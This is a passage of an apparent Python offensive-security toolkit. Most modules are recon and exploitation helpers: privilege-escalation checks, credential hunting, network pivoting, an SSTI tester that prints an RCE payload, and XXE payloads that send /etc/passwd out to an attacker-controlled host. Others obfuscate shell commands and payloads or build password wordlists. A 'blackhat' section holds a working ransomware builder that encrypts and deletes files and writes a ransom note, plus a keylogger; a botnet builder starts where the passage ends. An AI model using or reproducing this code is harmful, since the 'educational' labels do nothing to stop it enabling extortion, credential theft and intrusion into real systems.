        ("Unquoted service paths",     "wmic service get name,pathname,startmode | findstr /i auto | findstr /i /v \"c:\\windows\" | findstr /i /v \"\\\"\""),
        ("Stored credentials",         "cmdkey /list"),
        ("PowerShell history",         r"type %APPDATA%\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt 2>nul | tail -20"),
        ("SAM backup",                 r"dir /b /s C:\Windows\repair\SAM 2>nul"),
        ("Writable Program Files",     "icacls \"C:\\Program Files\" 2>nul | findstr /i \"(F)\\|(M)\\|(W)\" | findstr /i \"everyone\\|users\""),
        ("Antivirus running",          "sc query windefend 2>nul"),
        ("LAPS installed",             r'reg query "HKLM\SOFTWARE\Policies\Microsoft Services\AdmPwd" 2>nul'),
        ("WSL installed",              "wsl --list 2>nul"),
    ]

    for title, cmd in CHECKS:
        print(f"{Colors.CYAN}[>] {title}{Colors.END}")
        if live:
            try:
                result = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=10)
                for line in (result.stdout+result.stderr).strip().split("\n")[:6]:
                    if line.strip(): print(f"    {line}")
            except: pass
        else:
            print(f"    {Colors.YELLOW}CMD: {cmd}{Colors.END}")
        print()

    print(f"{Colors.CYAN}[*] Resources: WinPEAS, PowerUp.ps1, Seatbelt, LOLBAS{Colors.END}")


def credential_hunter():
    """90. Credential File Hunter"""
    start_path = input(f"{Colors.CYAN}Start path (or '.' for current): {Colors.END}").strip() or "."

    NAMES = ["*.env","*.env.*",".env","wp-config.php","settings.py","database.yml",
             "application.yml","application.properties","*.pem","*.key","*.pfx","*.p12",
             "id_rsa","id_dsa","id_ecdsa","id_ed25519","*.kdbx","shadow","master.passwd",
             "*.htpasswd","docker-compose.yml","terraform.tfvars","*.tfstate",
             "unattend.xml","web.config","credentials","passwords.txt","creds.txt"]

    PATTERNS = [
        (r'password\s*[=:]\s*\S+', "password"),
        (r'secret\s*[=:]\s*\S+',   "secret"),
        (r'api[_-]?key\s*[=:]\s*\S+',"api_key"),
        (r'AKIA[0-9A-Z]{16}',      "AWS key"),
        (r'-----BEGIN.*PRIVATE KEY',"private key"),
    ]

    print(f"\n{Colors.YELLOW}[*] Hunting credentials from {start_path}...{Colors.END}\n")
    found_files = []; found_secrets = []

    for root, dirs, files in os.walk(start_path):
        dirs[:] = [d for d in dirs if d not in {'.git','node_modules','__pycache__','vendor','venv'}]
        for fname in files:
            fp = os.path.join(root, fname)
            bn = fname.lower()
            if any(re.match(pat.replace("*",".*").replace(".", "\\.").lower(), bn) for pat in NAMES):
                print(f"{Colors.RED}[!] Sensitive file: {fp}{Colors.END}")
                found_files.append(fp)
            elif os.path.getsize(fp) < 500_000:
                try:
                    content = open(fp,'r',errors='ignore').read()
                    for pattern, label in PATTERNS:
                        if re.search(pattern, content, re.I):
                            m = re.search(pattern, content, re.I)
                            print(f"{Colors.YELLOW}[!] {label} in {fp}: {m.group()[:60]}{Colors.END}")
                            found_secrets.append(fp); break
                except: pass

    print(f"\n{Colors.CYAN}[*] {len(found_files)} sensitive files, {len(found_secrets)} files with secret patterns{Colors.END}")


def pivot_mapper():
    """91. Network Pivot Mapper"""
    print(f"\n{Colors.HEADER}=== Network Pivot Mapper ==={Colors.END}\n")

    print(f"{Colors.CYAN}[*] Network interfaces:{Colors.END}")
    subprocess.run("ip addr 2>/dev/null || ifconfig 2>/dev/null" if platform.system()!="Windows" else "ipconfig", shell=True)

    print(f"\n{Colors.CYAN}[*] ARP cache (recently seen hosts):{Colors.END}")
    subprocess.run("arp -n 2>/dev/null || ip neigh 2>/dev/null" if platform.system()!="Windows" else "arp -a", shell=True)

    print(f"\n{Colors.CYAN}[*] Routing table:{Colors.END}")
    subprocess.run("ip route 2>/dev/null || route -n 2>/dev/null" if platform.system()!="Windows" else "route print", shell=True)

    subnet = input(f"\n{Colors.CYAN}Internal subnet prefix for sweep (e.g. 10.10.10) or blank to skip: {Colors.END}").strip()
    if subnet:
        alive = []; lock = threading.Lock()
        def ping_check(i):
            ip = f"{subnet}.{i}"
            p = "-n" if platform.system()=="Windows" else "-c"
            r = subprocess.run(f"ping {p} 1 -W 1 {ip}", shell=True, capture_output=True)
            if r.returncode == 0:
                with lock: print(f"{Colors.GREEN}[+] {ip} UP{Colors.END}"); alive.append(ip)
        with concurrent.futures.ThreadPoolExecutor(max_workers=50) as ex:
            ex.map(ping_check, range(1,255))
        print(f"\n{Colors.CYAN}[*] {len(alive)} hosts alive{Colors.END}")

    print(f"\n{Colors.CYAN}[*] Pivot tunneling options:{Colors.END}")
    print("  SSH dynamic:  ssh -D 1080 user@pivot")
    print("  Chisel:       chisel client attacker:8080 R:socks")
    print("  ligolo-ng:    agent on target, proxy on attacker")
    print("  Proxychains:  proxychains nmap -sT -Pn internal_host")


def process_auditor():
    """92. Process & Service Auditor"""
    print(f"\n{Colors.HEADER}=== Process & Service Audit ==={Colors.END}\n")

    if platform.system() == "Windows":
        for label, cmd in [
            ("Running processes", "tasklist /v 2>nul"),
            ("Services",          "wmic service get name,pathname,startmode,state 2>nul | findstr /i auto | head -30"),
            ("Listening ports",   "netstat -tlnop 2>nul | head -30"),
        ]:
            print(f"{Colors.CYAN}[*] {label}:{Colors.END}")
            subprocess.run(cmd, shell=True)
            print()
    else:
        for label, cmd in [
            ("Processes (all users)",  "ps auxf 2>/dev/null | head -40"),
            ("Listening ports",        "ss -tlnp 2>/dev/null | head -30"),
            ("Systemd services",       "systemctl list-units --type=service --state=running 2>/dev/null | head -25"),
            ("Root processes",         "ps aux 2>/dev/null | grep '^root' | head -20"),
        ]:
            print(f"{Colors.CYAN}[*] {label}:{Colors.END}")
            subprocess.run(cmd, shell=True); print()

        print(f"{Colors.YELLOW}[*] Checking for writable service binaries...{Colors.END}")
        result = subprocess.run("ps aux 2>/dev/null | awk '{print $11}' | sort -u", shell=True, capture_output=True, text=True)
        for binary in result.stdout.strip().split("\n")[:30]:
            if binary.startswith("/") and os.path.exists(binary) and os.access(binary, os.W_OK):
                print(f"{Colors.RED}[!] Writable binary: {binary}{Colors.END}")


def sensitive_data_scanner():
    """93. Sensitive Data Pattern Scanner (PII + Secrets)"""
    path = input(f"{Colors.CYAN}Path to scan (file or directory): {Colors.END}").strip()
    if not os.path.exists(path):
        print(f"{Colors.RED}[-] Path not found{Colors.END}"); return

    PATTERNS = {
        "Credit Card":      r'\b(?:4[0-9]{12}(?:[0-9]{3})?|5[1-5][0-9]{14}|3[47][0-9]{13})\b',
        "SSN (US)":         r'\b\d{3}-\d{2}-\d{4}\b',
        "Email Address":    r'\b[a-zA-Z0-9._%+\-]+@[a-zA-Z0-9.\-]+\.[a-zA-Z]{2,}\b',
        "AWS Access Key":   r'AKIA[0-9A-Z]{16}',
        "Private Key":      r'-----BEGIN (RSA |EC |OPENSSH )?PRIVATE KEY',
        "Password in text": r'(?i)password["\s]*[=:]["\s]*[^\s"\']{4,}',
        "JWT Token":        r'eyJ[a-zA-Z0-9_-]{10,}\.[a-zA-Z0-9_-]{10,}\.[a-zA-Z0-9_-]{10,}',
        "Database URL":     r'(postgres|mysql|mongodb|redis)://[a-zA-Z0-9:@._/\-]+',
        "IBAN":             r'\b[A-Z]{2}\d{2}[A-Z0-9]{4}\d{7}[A-Z0-9]{0,16}\b',
    }

    print(f"\n{Colors.YELLOW}[*] Scanning {path} for sensitive data patterns...{Colors.END}\n")
    total = defaultdict(int)

    def scan_file(fp):
        try:
            if os.path.getsize(fp) > 10_000_000: return
            with open(fp,'r',errors='ignore') as f:
                for lineno, line in enumerate(f, 1):
                    for label, pattern in PATTERNS.items():
                        if re.search(pattern, line):
                            print(f"{Colors.RED}[!] {label}{Colors.END}  {fp}:{lineno}  {line.strip()[:70]}")
                            total[label] += 1
        except: pass

    if os.path.isfile(path): scan_file(path)
    else:
        for root, dirs, files in os.walk(path):
            dirs[:] = [d for d in dirs if d not in {'node_modules','__pycache__','.git','venv'}]
            for f in files: scan_file(os.path.join(root,f))

    print(f"\n{Colors.CYAN}[*] Summary:{Colors.END}")
    for label, count in sorted(total.items(), key=lambda x:-x[1]):
        print(f"  {Colors.RED if count else Colors.GREEN}{label}: {count}{Colors.END}")


# ══════════════════════════════════════════════════════════════════════════════
#  ADVANCED RECON + VULN TESTING (94-100)
# ══════════════════════════════════════════════════════════════════════════════

def cert_transparency_monitor():
    """94. Certificate Transparency Log Monitor"""
    domain = input(f"{Colors.CYAN}Target domain: {Colors.END}").strip()
    print(f"\n{Colors.YELLOW}[*] Querying crt.sh for {domain}...{Colors.END}\n")

    try:
        r = requests.get(f"https://crt.sh/?q=%.{domain}&output=json", timeout=15,
                         headers={"User-Agent":"Mozilla/5.0"})
        entries = r.json()
        seen = set(); subdomains = []
        for e in entries:
            for n in e.get("name_value","").split("\n"):
                n = n.strip().lstrip("*.")
                if n and n not in seen and domain in n:
                    seen.add(n); subdomains.append((n, e.get("not_before","")[:10]))

        subdomains.sort(key=lambda x: x[0])
        print(f"{Colors.GREEN}[+] {len(subdomains)} unique subdomain(s) from CT logs:{Colors.END}\n")
        for sub, date in subdomains:
            print(f"  {Colors.CYAN}{sub:<50}{Colors.END}  cert: {date}")

        if subdomains and input(f"\n{Colors.CYAN}Resolve all to IPs? [y/N]: {Colors.END}").lower()=="y":
            print()
            for sub, _ in subdomains[:30]:
                try:
                    ip = socket.gethostbyname(sub)
                    print(f"  {Colors.GREEN}{sub:<50} -> {ip}{Colors.END}")
                except:
                    print(f"  {Colors.YELLOW}{sub:<50} -> (no resolve){Colors.END}")

        interesting = ["admin","dev","staging","test","internal","vpn","git","jenkins","api","portal"]
        hits = [s for s,_ in subdomains if any(k in s.lower() for k in interesting)]
        if hits:
            print(f"\n{Colors.RED}[!] Interesting subdomains:{Colors.END}")
            for h in hits: print(f"  {h}")
    except Exception as e:
        print(f"{Colors.RED}[-] {e}{Colors.END}")


def email_pattern_guesser():
    """95. Email Pattern Guesser + SMTP Verify"""
    domain = input(f"{Colors.CYAN}Target domain: {Colors.END}").strip()
    first  = input(f"{Colors.CYAN}First name: {Colors.END}").strip().lower()
    last   = input(f"{Colors.CYAN}Last name: {Colors.END}").strip().lower()

    patterns = {
        f"{first}@{domain}":          "first",
        f"{last}@{domain}":           "last",
        f"{first}.{last}@{domain}":   "first.last",
        f"{last}.{first}@{domain}":   "last.first",
        f"{first}{last}@{domain}":    "firstlast",
        f"{first[0]}{last}@{domain}": "flast",
        f"{first}.{last[0]}@{domain}":"first.l",
        f"{first[0]}.{last}@{domain}":"f.last",
        f"{first}_{last}@{domain}":   "first_last",
        f"{first}-{last}@{domain}":   "first-last",
        f"{first[0]}{last[0]}@{domain}":"fl",
    }

    print(f"\n{Colors.GREEN}[+] Email patterns for {first} {last}@{domain}:{Colors.END}\n")
    for email, pattern in patterns.items():
        print(f"  {Colors.CYAN}{pattern:<15}{Colors.END}  {email}")

    # SMTP VRFY attempt
    print(f"\n{Colors.YELLOW}[*] Attempting SMTP verification (may be blocked by most servers)...{Colors.END}")
    try:
        import smtplib, dns.resolver
        mx_host = str(list(dns.resolver.resolve(domain,'MX'))[0].exchange).rstrip(".")
        for email in list(patterns.keys())[:3]:
            try:
                smtp = smtplib.SMTP(mx_host, 25, timeout=5)
                smtp.ehlo(); smtp.mail("")
                code, _ = smtp.rcpt(email)
                smtp.quit()
                if code == 250:
                    print(f"{Colors.GREEN}[+] VALID (RCPT 250): {email}{Colors.END}")
                else:
                    print(f"{Colors.YELLOW}[-] Rejected ({code}): {email}{Colors.END}")
            except: break
    except Exception as e:
        print(f"  (Could not verify: {e})")

    print(f"\n{Colors.CYAN}[*] Use hunter.io, snov.io, or emailhippo for verification at scale{Colors.END}")


def ssti_tester():
    """96. SSTI Tester"""
    url   = input(f"{Colors.CYAN}Target URL with input parameter: {Colors.END}")
    param = input(f"{Colors.CYAN}Parameter name to test: {Colors.END}").strip()

    PAYLOADS = [
        ("{{7*7}}",         "49",      "Jinja2/Twig"),
        ("${7*7}",          "49",      "Thymeleaf/Groovy"),
        ("#{7*7}",          "49",      "Java EL"),
        ("<%= 7*7 %>",      "49",      "ERB/JSP"),
        ("{{7*'7'}}",       "7777777", "Twig (PHP)"),
        ("${{7*7}}",        "49",      "FreeMarker"),
        ("{7*7}",           "49",      "Smarty"),
        ("@(7*7)",          "49",      "Razor (.NET)"),
        ("*{7*7}",          "49",      "Spring EL"),
        ("{{''.__class__}}","class",   "Jinja2 deep"),
    ]

    parsed = urlparse(url); base_params = dict(urllib.parse.parse_qsl(parsed.query))
    print(f"\n{Colors.YELLOW}[*] Testing SSTI on ?{param}=...{Colors.END}\n")
    issues = []

    for payload, expected, engine in PAYLOADS:
        test_params = {**base_params, param: payload}
        test_url = parsed._replace(query=urllib.parse.urlencode(test_params)).geturl()
        try:
            r = requests.get(test_url, timeout=5)
            if expected in r.text:
                print(f"{Colors.RED}[CRITICAL] SSTI CONFIRMED! Engine: {engine}{Colors.END}")
                print(f"  Payload: {payload}")
                issues.append(f"SSTI/{engine}: {payload}")
            else:
                print(f"{Colors.GREEN}[ OK ] {payload:<25} -> not evaluated{Colors.END}")
        except: pass

    if issues:
        print(f"\n{Colors.RED}[!] SSTI found! Jinja2 RCE:{Colors.END}")
        print("  {{config.__class__.__init__.__globals__['os'].popen('id').read()}}")
    else:
        print(f"\n{Colors.GREEN}[+] No SSTI detected{Colors.END}")


def xxe_generator():
    """97. XXE Payload Generator"""
    your_ip = input(f"{Colors.CYAN}Your IP (for OOB callbacks): {Colors.END}").strip()
    port    = input(f"{Colors.CYAN}Your listener port [4444]: {Colors.END}").strip() or "4444"

    print(f"\n{Colors.GREEN}[+] XXE Payloads:{Colors.END}\n")

    payloads = {
        "Classic -- /etc/passwd": f"""<?xml version="1.0"?>
<!DOCTYPE root [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<root>&xxe;</root>""",

        "Classic -- Windows win.ini": f"""<?xml version="1.0"?>
<!DOCTYPE root [<!ENTITY xxe SYSTEM "file:///c:/windows/win.ini">]>
<root>&xxe;</root>""",

        "OOB (Blind) via DTD": f"""<?xml version="1.0"?>
<!DOCTYPE root [
  <!ENTITY % dtd SYSTEM "http://{your_ip}:{port}/evil.dtd">
  %dtd; %file; %exfil;
]><root/>

<!-- evil.dtd (serve via python3 -m http.server {port}): -->
<!ENTITY % data SYSTEM "file:///etc/passwd">
<!ENTITY % file "<!ENTITY &#37; exfil SYSTEM 'http://{your_ip}:{port}/?x=%data;'>">""",

        "SSRF -- AWS IMDS": f"""<?xml version="1.0"?>
<!DOCTYPE root [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/">]>
<root>&xxe;</root>""",

        "XInclude (DOCTYPE blocked)": """<foo xmlns:xi="http://www.w3.org/2001/XInclude">
  <xi:include parse="text" href="file:///etc/passwd"/>
</foo>""",

        "Billion Laughs DoS (CAUTION)": """<?xml version="1.0"?>
<!DOCTYPE lolz [
  <!ENTITY lol "lol">
  <!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;">
  <!ENTITY lol3 "&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;">
]><lolz>&lol3;</lolz>""",
    }

    for title, payload in payloads.items():
        print(f"{Colors.CYAN}[{title}]{Colors.END}")
        print(payload); print()

    print(f"{Colors.YELLOW}[*] OOB workflow: 1) python3 -m http.server {port}  2) serve evil.dtd  3) send payload{Colors.END}")


def http_smuggling_probe():
    """98. HTTP Request Smuggling Probe"""
    url = input(f"{Colors.CYAN}Target URL: {Colors.END}").strip()
    parsed = urlparse(url); host = parsed.hostname; path = parsed.path or "/"

    print(f"\n{Colors.YELLOW}[*] Probing HRS on {host}...{Colors.END}\n")

    # Test obfuscated TE header variants
    te_variants = [
        "Transfer-Encoding: xchunked",
        "Transfer-Encoding: chunked, x",
        "Transfer-Encoding:\tchunked",
        "X: X\nTransfer-Encoding: chunked",
        "Transfer-Encoding: [chunked]",
    ]
    print(f"{Colors.CYAN}[*] Testing TE header obfuscation responses:{Colors.END}\n")
    for variant in te_variants:
        try:
            hdr_name, hdr_val = variant.split(":",1)
            r = requests.post(url, headers={hdr_name.strip():hdr_val.strip(),
                              "Content-Length":"5"}, data="12345", timeout=5)
            print(f"  {variant[:55]:<57} -> {r.status_code}")
        except: pass

    print(f"""
{Colors.CYAN}[*] Reliable HRS testing tools:{Colors.END}
  python3 smuggler.py -u {url}
  (git clone https://github.com/defparam/smuggler)

  Burp Suite Pro -> HTTP Request Smuggler extension (most reliable)

{Colors.CYAN}[*] H2 desync (HTTP/2 -> HTTP/1.1 downgrade):{Colors.END}
  h2csmuggler.py -x {url} --test
""")


def cve_lookup():
    """99. CVE Lookup by Product/Version (NVD API)"""
    product = input(f"{Colors.CYAN}Product name (e.g. apache, openssl): {Colors.END}").strip()
    version = input(f"{Colors.CYAN}Version (e.g. 2.4.49, or blank for all): {Colors.END}").strip()

    print(f"\n{Colors.YELLOW}[*] Querying NVD for '{product} {version}'...{Colors.END}\n")

    try:
        r = requests.get("https://services.nvd.nist.gov/rest/json/cves/2.0",
                         params={"keywordSearch":f"{product} {version}".strip(),"resultsPerPage":10},
                         headers={"User-Agent":"EthHackTK/4.0"}, timeout=15)

        if r.status_code != 200:
            print(f"{Colors.RED}[-] NVD API error: {r.status_code}{Colors.END}"); return

        data  = r.json()
        total = data.get("totalResults",0)
        vulns = data.get("vulnerabilities",[])
        print(f"{Colors.CYAN}[*] Total CVEs: {total} (showing {len(vulns)}){Colors.END}\n")

        for item in vulns:
            cve  = item.get("cve",{})
            cid  = cve.get("id","N/A")
            desc = next((d["value"] for d in cve.get("descriptions",[]) if d.get("lang")=="en"),"N/A")[:120]
            metrics = cve.get("metrics",{})
            score = "N/A"; sev = ""
            for vk in ["cvssMetricV31","cvssMetricV30","cvssMetricV2"]:
                m = metrics.get(vk,[])
                if m:
                    score = m[0].get("cvssData",{}).get("baseScore","N/A")
                    sev   = m[0].get("cvssData",{}).get("baseSeverity",m[0].get("baseSeverity",""))
                    break
            try: s=float(score); color=Colors.RED if s>=9 else Colors.YELLOW if s>=7 else Colors.CYAN if s>=4 else Colors.GREEN
            except: color=Colors.END
            print(f"{color}[{cid}] CVSS:{score} {sev}{Colors.END}")
            print(f"  {desc}")
            print(f"  https://nvd.nist.gov/vuln/detail/{cid}\n")
    except Exception as e:
        print(f"{Colors.RED}[-] {e}{Colors.END}")
        print(f"{Colors.CYAN}[*] Manual: https://nvd.nist.gov/vuln/search?query={urllib.parse.quote(product+' '+version)}{Colors.END}")


def cvss_calculator():
    """100. CVSS v3.1 Score Calculator"""
    print(f"\n{Colors.HEADER}=== CVSS v3.1 Base Score Calculator ==={Colors.END}\n")

    def choose(label, options):
        print(f"{Colors.CYAN}{label}:{Colors.END}")
        for i,(k,d) in enumerate(options.items(),1): print(f"  {i}) {k} -- {d}")
        while True:
            try:
                sel = int(input("  Choice: "))-1
                if 0 <= sel < len(options): return list(options.keys())[sel]
            except: pass

    AV = choose("Attack Vector",      {"N":"Network","A":"Adjacent","L":"Local","P":"Physical"})
    AC = choose("Attack Complexity",  {"L":"Low","H":"High"})
    PR = choose("Privileges Required",{"N":"None","L":"Low","H":"High"})
    UI = choose("User Interaction",   {"N":"None","R":"Required"})
    S  = choose("Scope",              {"U":"Unchanged","C":"Changed"})
    C  = choose("Confidentiality",    {"N":"None","L":"Low","H":"High"})
    I  = choose("Integrity",          {"N":"None","L":"Low","H":"High"})
    A  = choose("Availability",       {"N":"None","L":"Low","H":"High"})

    AV_s  = {"N":0.85,"A":0.62,"L":0.55,"P":0.2}
    AC_s  = {"L":0.77,"H":0.44}
    PR_s  = {"U":{"N":0.85,"L":0.62,"H":0.27},"C":{"N":0.85,"L":0.68,"H":0.50}}
    UI_s  = {"N":0.85,"R":0.62}
    CIA_s = {"N":0,"L":0.22,"H":0.56}

    iss = 1-((1-CIA_s[C])*(1-CIA_s[I])*(1-CIA_s[A]))
    impact = 6.42*iss if S=="U" else 7.52*(iss-0.029)-3.25*((iss-0.02)**15)
    exploitability = 8.22*AV_s[AV]*AC_s[AC]*PR_s[S][PR]*UI_s[UI]

    if impact <= 0: score = 0.0
    elif S=="U":    score = min(impact+exploitability, 10)
    else:           score = min(1.08*(impact+exploitability), 10)

    score = math.ceil(score*10)/10

    sev, color = (("CRITICAL",Colors.RED) if score>=9 else ("HIGH",Colors.RED) if score>=7
                  else ("MEDIUM",Colors.YELLOW) if score>=4 else ("LOW",Colors.CYAN) if score>0
                  else ("NONE",Colors.GREEN))

    vector = f"CVSS:3.1/AV:{AV}/AC:{AC}/PR:{PR}/UI:{UI}/S:{S}/C:{C}/I:{I}/A:{A}"
    print(f"\n{color}{Colors.BOLD}Score: {score} -- {sev}{Colors.END}")
    print(f"{Colors.CYAN}Vector: {vector}{Colors.END}")
    print(f"\n{Colors.CYAN}Full breakdown: https://www.first.org/cvss/calculator/3.1#{vector}{Colors.END}")


# ══════════════════════════════════════════════════════════════════════════════
#  PAYLOAD ENCODER / OBFUSCATOR (101-104)
# ══════════════════════════════════════════════════════════════════════════════

def multi_layer_encoder():
    """101. Multi-Layer Payload Encoder"""
    payload = input(f"{Colors.CYAN}Payload to encode: {Colors.END}")
    print(f"\n{Colors.GREEN}[+] Encodings:{Colors.END}\n")

    results = {
        "Base64":          base64.b64encode(payload.encode()).decode(),
        "Base64 x2":       base64.b64encode(base64.b64encode(payload.encode())).decode(),
        "URL encoded":     urllib.parse.quote(payload),
        "Double URL":      urllib.parse.quote(urllib.parse.quote(payload)),
        "Hex":             payload.encode().hex(),
        "Hex (\\x)":       "".join(f"\\x{c:02x}" for c in payload.encode()),
        "Unicode (\\u)":   "".join(f"\\u{ord(c):04x}" for c in payload),
        "HTML entities":   "".join(f"&#{ord(c)};" for c in payload),
        "HTML hex":        "".join(f"&#x{ord(c):02x};" for c in payload),
        "Base64->URL":     urllib.parse.quote(base64.b64encode(payload.encode()).decode()),
        "ROT13":           payload.translate(str.maketrans(
                           'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz',
                           'NOPQRSTUVWXYZABCDEFGHIJKLMnopqrstuvwxyzabcdefghijklm')),
    }

    for name, encoded in results.items():
        print(f"{Colors.CYAN}{name:<20}{Colors.END}  {encoded[:100]}")


def url_encoder():
    """102. URL / Unicode / HTML Entity Encoder"""
    text = input(f"{Colors.CYAN}Text to encode: {Colors.END}")
    print(f"\n{Colors.GREEN}[+] Encodings:{Colors.END}\n")
    print(f"{Colors.CYAN}URL (standard):  {Colors.END}{urllib.parse.quote(text)}")
    print(f"{Colors.CYAN}URL (full):      {Colors.END}{urllib.parse.quote(text, safe='')}")
    print(f"{Colors.CYAN}Double URL:      {Colors.END}{urllib.parse.quote(urllib.parse.quote(text, safe=''), safe='')}")
    print(f"{Colors.CYAN}HTML decimal:    {Colors.END}{''.join(f'&#{ord(c)};' for c in text)}")
    print(f"{Colors.CYAN}HTML hex:        {Colors.END}{''.join(f'&#x{ord(c):x};' for c in text)}")
    print(f"{Colors.CYAN}UTF-16 BE hex:   {Colors.END}{text.encode('utf-16-be').hex()}")
    mixed = "".join(urllib.parse.quote(c) if i%2==0 else c for i,c in enumerate(text))
    print(f"{Colors.CYAN}Mixed URL:       {Colors.END}{mixed}")
    try: print(f"{Colors.CYAN}Punycode:        {Colors.END}{text.encode('punycode').decode()}")
    except: pass


def shell_obfuscator():
    """103. Shell Command Obfuscator"""
    cmd = input(f"{Colors.CYAN}Shell command to obfuscate: {Colors.END}").strip()
    print(f"\n{Colors.GREEN}[+] Obfuscated variants:{Colors.END}\n")

    b64 = base64.b64encode(cmd.encode()).decode()
    variants = {
        "Bash base64":         f"bash<<<$(base64 -d<<<{b64})",
        "Bash eval+base64":    f"eval $(echo {b64}|base64 -d)",
        "$IFS (space bypass)": cmd.replace(" ","${IFS}"),
        "printf hex":          f'$(printf "{" ".join(f"{chr(92)}x{ord(c):02x}" for c in cmd)}")',
        "Quote insertion":     "".join(f'"{c}"' if c.isalpha() else c for c in cmd),
        "Wildcard trick":      cmd.replace("cat","/bin/c?t").replace("bash","/bin/b??h"),
    }
    if any(k in cmd.lower() for k in ["powershell","invoke","iex"]):
        ps_b64 = base64.b64encode(cmd.encode("utf-16-le")).decode()
        variants["PowerShell -enc"] = f"powershell -enc {ps_b64}"

    for name, v in variants.items():
        print(f"{Colors.CYAN}{name:<25}{Colors.END}  {v[:100]}")

    print(f"\n{Colors.CYAN}[*] More: https://github.com/nicowillis/basmid{Colors.END}")


def targeted_wordlist():
    """104. Targeted Wordlist Builder from OSINT Profile"""
    company  = input(f"{Colors.CYAN}Company name: {Colors.END}").strip()
    domain   = input(f"{Colors.CYAN}Domain (e.g. company.com): {Colors.END}").strip()
    names    = input(f"{Colors.CYAN}Employee names (CSV): {Colors.END}").strip()
    keywords = input(f"{Colors.CYAN}Extra keywords (products, city) CSV: {Colors.END}").strip()
    years    = input(f"{Colors.CYAN}Relevant years CSV [2023,2024]: {Colors.END}").strip()

    wordlist = set()
    yr_list  = [y.strip() for y in years.split(",")] if years else ["2024","2023","2022",str(datetime.now().year)]
    SPECIAL  = ["!","@","#","$","?","1","123","1234"]

    seeds = [company.lower(), company.capitalize()]
    if domain: seeds.append(domain.split(".")[0].lower())
    for name in names.split(","):
        n = name.strip().lower()
        if n:
            seeds.append(n)
            parts = n.split()
            if len(parts) >= 2:
                seeds += [parts[0], parts[-1], f"{parts[0]}{parts[-1]}", f"{parts[0][0]}{parts[-1]}"]
    for kw in keywords.split(","):
        k = kw.strip().lower()
        if k: seeds.append(k)

    for seed in seeds:
        if not seed: continue
        for base in [seed, seed.capitalize(), seed.upper()]:
            wordlist.add(base)
            leet = base.translate(str.maketrans("aeios","43105"))
            wordlist.add(leet)
            for yr in yr_list:
                wordlist.add(f"{base}{yr}")
                for sp in SPECIAL: wordlist.add(f"{base}{yr}{sp}")
            for sp in SPECIAL: wordlist.add(f"{base}{sp}")
            for n in range(1,51): wordlist.add(f"{base}{n:02d}")

    print(f"\n{Colors.GREEN}[+] Generated {len(wordlist)} unique words{Colors.END}")
    if input(f"{Colors.CYAN}Save to file? [y/N]: {Colors.END}").lower()=="y":
        fname = f"wordlist_{company or 'target'}_{datetime.now().strftime('%Y%m%d')}.txt"
        with open(fname,"w") as f: f.write("\n".join(sorted(wordlist))+"\n")
        print(f"{Colors.GREEN}[+] Saved: {fname}{Colors.END}")
        print(f"{Colors.CYAN}[*] Combine: cat wordlist.txt rockyou.txt | sort -u > combined.txt{Colors.END}")
    else:
        for w in list(wordlist)[:25]: print(f"  {w}")
        if len(wordlist) > 25: print(f"  ... and {len(wordlist)-25} more")



# ═══════════════════════════════════════════════════════════════════════════════
# BLACKHAT MODULES (105-119)
# ═══════════════════════════════════════════════════════════════════════════════
def ransomware_builder():
    """105. Ransomware Builder"""
    try:
        from cryptography.fernet import Fernet
    except ImportError:
        print(f"{Colors.RED}[-] Cryptography library not installed.{Colors.END}")
        print(f"{Colors.YELLOW}[*] Install with: pip install cryptography{Colors.END}")
        return

    print(f"{Colors.RED}[*] Ransomware Builder - EDUCATIONAL USE ONLY{Colors.END}")
    target_dir = input(f"{Colors.CYAN}Target directory for testing: {Colors.END}")
    extension = input(f"{Colors.CYAN}File extension to encrypt (e.g., .txt): {Colors.END}")
    # Generate encryption key
    key = Fernet.generate_key()
    cipher = Fernet(key)
    print(f"{Colors.YELLOW}[!] Encryption key: {key.decode()}{Colors.END}")
    encrypted_count = 0
    for root, dirs, files in os.walk(target_dir):
        for file in files:
            if file.endswith(extension):
                file_path = os.path.join(root, file)
                try:
                    with open(file_path, 'rb') as f:
                        data = f.read()
                    encrypted_data = cipher.encrypt(data)
                    with open(file_path + '.encrypted', 'wb') as f:
                        f.write(encrypted_data)
                    os.remove(file_path)
                    encrypted_count += 1
                    print(f"{Colors.RED}[+] Encrypted: {file_path}{Colors.END}")
                except Exception as e:
                    print(f"{Colors.YELLOW}[-] Failed to encrypt {file_path}: {e}{Colors.END}")
    # Create ransom note
    ransom_note = """
YOUR FILES HAVE BEEN ENCRYPTED!

To recover your files, send 0.1 BTC to: 1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa
Encryption key: {}

Contact: evil@darkweb.onion
""".format(key.decode())

    with open(os.path.join(target_dir, 'README_DECRYPT.txt'), 'w') as f:
        f.write(ransom_note)
    print(f"{Colors.RED}[!] Encrypted {encrypted_count} files{Colors.END}")
    print(f"{Colors.RED}[!] Ransom note created{Colors.END}")
def keylogger_builder():
    """106. Keylogger Builder"""
    try:
        import keyboard
    except ImportError:
        print(f"{Colors.RED}[-] Keyboard library not installed.{Colors.END}")
        print(f"{Colors.YELLOW}[*] Install with: pip install keyboard{Colors.END}")
        return

    from datetime import datetime

    print(f"{Colors.RED}[*] Keylogger Builder - EDUCATIONAL USE ONLY{Colors.END}")
    log_file = input(f"{Colors.CYAN}Log file path: {Colors.END}")
    email = input(f"{Colors.CYAN}Email to send logs (optional): {Colors.END}")
    def on_key_press(event):
        timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        log_entry = f"{timestamp} - {event.name} - {event.event_type}\n"
        with open(log_file, 'a') as f:
            f.write(log_entry)
        print(f"{Colors.RED}[+] Logged: {event.name}{Colors.END}")
    print(f"{Colors.YELLOW}[!] Starting keylogger... Press Ctrl+C to stop{Colors.END}")
    try:
        keyboard.on_press(on_key_press)
        keyboard.wait()
    except KeyboardInterrupt:
        print(f"{Colors.YELLOW}[!] Keylogger stopped{Colors.END}")
def botnet_builder():
    """107. Botnet Builder"""
    import socket, threading, json

    print(f"{Colors.RED}[*] Botnet Builder - EDUCATIONAL USE ONLY{Colors.END}")
